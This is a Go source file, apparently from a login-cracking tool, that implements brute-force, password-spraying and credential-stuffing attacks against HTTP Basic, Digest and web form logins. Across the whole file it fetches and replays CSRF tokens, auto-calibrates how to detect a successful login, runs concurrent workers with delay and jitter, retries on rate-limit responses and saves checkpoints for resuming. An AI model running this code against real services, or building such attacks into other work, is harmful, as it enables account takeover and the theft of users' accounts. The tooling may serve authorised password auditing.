package attack

import (
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/big"
	mrand "math/rand"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/fecailabs/cram/internal/httpx"
)

type Job struct {
	User string
	Pass string
}

type Found struct {
	User string
	Pass string
}

type CSRF struct {
	URL     string
	Pattern *regexp.Regexp
	Field   string
}

type Config struct {
	URL         string
	Method      string
	Template    string
	Basic       bool
	Digest      bool
	Raw         bool
	Headers     map[string]string
	Decider     Decider
	Auto        bool
	CSRF        *CSRF
	Options     httpx.Options
	Concurrency int
	Delay       time.Duration
	Jitter      time.Duration
	StopUser    bool
	StopAll     bool
	Max         int
	Retry       int
	Verbose     bool
	ResumePath  string
}

func substitute(template, user, pass, token string) string {
	replacer := strings.NewReplacer(
		"^USER^", url.QueryEscape(user),
		"^PASS^", url.QueryEscape(pass),
		"^CSRF^", url.QueryEscape(token),
	)
	return replacer.Replace(template)
}

func substituteHeaders(headers map[string]string, user, pass, token string) map[string]string {
	out := make(map[string]string, len(headers))
	for key, value := range headers {
		out[key] = substitute(value, user, pass, token)
	}
	return out
}

func (cfg *Config) probe(shared *httpx.Client) func(Job) (*httpx.Response, error) {
	return func(job Job) (*httpx.Response, error) {
		if cfg.Basic {
			headers := substituteHeaders(cfg.Headers, job.User, job.Pass, "")
			token := base64.StdEncoding.EncodeToString([]byte(job.User + ":" + job.Pass))
			headers["Authorization"] = "Basic " + token
			return cfg.retry(func() (*httpx.Response, error) {
				return shared.Send(http.MethodGet, cfg.URL, "", headers)
			})
		}

		if cfg.Digest {
			headers := substituteHeaders(cfg.Headers, job.User, job.Pass, "")
			challenge, err := shared.Send(http.MethodGet, cfg.URL, "", headers)
			if err != nil {
				return nil, err
			}
			header := digestHeader(challenge.Headers.Get("WWW-Authenticate"), job.User, job.Pass, cfg.Method, requestURI(cfg.URL))
			headers["Authorization"] = header
			return cfg.retry(func() (*httpx.Response, error) {
				return shared.Send(cfg.Method, cfg.URL, "", headers)
			})
		}

		client := shared
		token := ""
		if cfg.CSRF != nil {
			options := cfg.Options
			options.Jar = true
			client = httpx.New(options)
			page, err := client.Send(http.MethodGet, cfg.CSRF.URL, "", substituteHeaders(cfg.Headers, job.User, job.Pass, ""))
			if err != nil {
				return nil, err
			}
			token = extract(cfg.CSRF.Pattern, page.Body)
		}

		headers := substituteHeaders(cfg.Headers, job.User, job.Pass, token)
		target := substitute(cfg.URL, job.User, job.Pass, token)
		body := substitute(cfg.Template, job.User, job.Pass, token)

		if cfg.CSRF != nil && cfg.CSRF.Field != "" && !strings.Contains(cfg.Template, "^CSRF^") {
			if body != "" {
				body += "&"
			}
			body += cfg.CSRF.Field + "=" + url.QueryEscape(token)
		}

		if !cfg.Raw && cfg.Method == http.MethodGet && body != "" {
			separator := "?"
			if strings.Contains(target, "?") {
				separator = "&"
			}
			target += separator + body
			body = ""
		}

		local := client
		return cfg.retry(func() (*httpx.Response, error) {
			return local.Send(cfg.Method, target, body, headers)
		})
	}
}

func (cfg *Config) retry(call func() (*httpx.Response, error)) (*httpx.Response, error) {
	var response *httpx.Response
	var err error
	for attempt := 0; attempt <= cfg.Retry; attempt++ {
		response, err = call()
		if err == nil && response.Status != 429 && response.Status != 503 {
			return response, nil
		}
		if attempt < cfg.Retry {
			time.Sleep(time.Duration(attempt+1) * 400 * time.Millisecond)
		}
	}
	return response, err
}

func extract(pattern *regexp.Regexp, body string) string {
	if pattern == nil {
		return ""
	}
	groups := pattern.FindStringSubmatch(body)
	if len(groups) > 1 {
		return groups[1]
	}
	if len(groups) == 1 {
		return groups[0]
	}
	return ""
}

func Run(cfg *Config, jobs []Job) []Found {
	shared := httpx.New(cfg.Options)
	probe := cfg.probe(shared)

	decider := cfg.Decider
	if cfg.Auto {
		if baseline, err := probe(Job{User: bogus(), Pass: bogus()}); err == nil && baseline != nil {
			decider = Calibrate(baseline)
		}
	}
	if decider == nil {
		return nil
	}

	start := 0
	var found []Found
	if cfg.ResumePath != "" {
		if watermark, saved, ok := loadCheckpoint(cfg.ResumePath); ok {
			start = watermark
			found = saved
		}
	}
	if start >= len(jobs) {
		return found
	}

	done := make([]bool, len(jobs))
	for index := 0; index < start; index++ {
		done[index] = true
	}
	watermark := start

	var solved sync.Map
	for _, credential := range found {
		solved.Store(credential.User, true)
	}
	var stopped atomic.Bool
	var attempts atomic.Int64
	var mutex sync.Mutex

	channel := make(chan int)
	var group sync.WaitGroup
	workers := cfg.Concurrency
	if workers < 1 {
		workers = 1
	}

	for index := 0; index < workers; index++ {
		group.Add(1)
		go func() {
			defer group.Done()
			for idx := range channel {
				if stopped.Load() {
					markDone(cfg, &mutex, done, &watermark, &found, idx)
					continue
				}
				if cfg.StopUser {
					if _, ok := solved.Load(jobs[idx].User); ok {
						markDone(cfg, &mutex, done, &watermark, &found, idx)
						continue
					}
				}
				if cfg.Max > 0 && attempts.Load() >= int64(cfg.Max) {
					continue
				}
				if cfg.Delay > 0 || cfg.Jitter > 0 {
					wait := cfg.Delay
					if cfg.Jitter > 0 {
						wait += time.Duration(mrand.Int63n(int64(cfg.Jitter)))
					}
					time.Sleep(wait)
				}
				attempts.Add(1)
				response, err := probe(jobs[idx])
				hit := err == nil && response != nil && decider.Succeeded(response)
				if cfg.Verbose && response != nil {
					verbose(&mutex, jobs[idx], response, hit)
				}
				if hit {
					mutex.Lock()
					found = append(found, Found{User: jobs[idx].User, Pass: jobs[idx].Pass})
					mutex.Unlock()
					solved.Store(jobs[idx].User, true)
					if cfg.StopAll {
						stopped.Store(true)
					}
				}
				markDone(cfg, &mutex, done, &watermark, &found, idx)
			}
		}()
	}

	for index := start; index < len(jobs); index++ {
		channel <- index
	}
	close(channel)
	group.Wait()

	if cfg.ResumePath != "" {
		mutex.Lock()
		saveCheckpoint(cfg.ResumePath, watermark, found)
		mutex.Unlock()
	}
	return found
}

func markDone(cfg *Config, mutex *sync.Mutex, done []bool, watermark *int, found *[]Found, idx int) {
	mutex.Lock()
	done[idx] = true
	for *watermark < len(done) && done[*watermark] {
		*watermark++
	}
	current := *watermark
	snapshot := append([]Found(nil), *found...)
	mutex.Unlock()
	if cfg.ResumePath != "" && current%25 == 0 {
		saveCheckpoint(cfg.ResumePath, current, snapshot)
	}
}

func verbose(mutex *sync.Mutex, job Job, response *httpx.Response, hit bool) {
	mutex.Lock()
	defer mutex.Unlock()
	mark := "-"
	if hit {
		mark = "+"
	}
	fmt.Fprintf(os.Stderr, "[%s] %s:%s  status=%d len=%d\n", mark, job.User, job.Pass, response.Status, response.Length)
}

func bogus() string {
	const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
	out := make([]byte, 16)
	for index := range out {
		pick, err := rand.Int(rand.Reader, big.NewInt(int64(len(alphabet))))
		if err != nil {
			out[index] = alphabet[index%len(alphabet)]
			continue
		}
		out[index] = alphabet[pick.Int64()]
	}
	return "zz" + string(out)
}

func BuildJobs(strategy string, users, passwords []string, combos []Job) []Job {
	switch strategy {
	case "stuff":
		return combos
	case "spray":
		var jobs []Job
		for _, pass := range passwords {
			for _, user := range users {
				jobs = append(jobs, Job{User: user, Pass: pass})
			}
		}
		return jobs
	default:
		var jobs []Job
		for _, user := range users {
			for _, pass := range passwords {
				jobs = append(jobs, Job{User: user, Pass: pass})
			}
		}
		return jobs
	}
}

func requestURI(target string) string {
	parsed, err := url.Parse(target)
	if err != nil {
		return target
	}
	uri := parsed.RequestURI()
	if uri == "" {
		return "/"
	}
	return uri
}

func randomHex() string {
	buffer := make([]byte, 8)
	if _, err := rand.Read(buffer); err != nil {
		return "63726164"
	}
	return hex.EncodeToString(buffer)
}
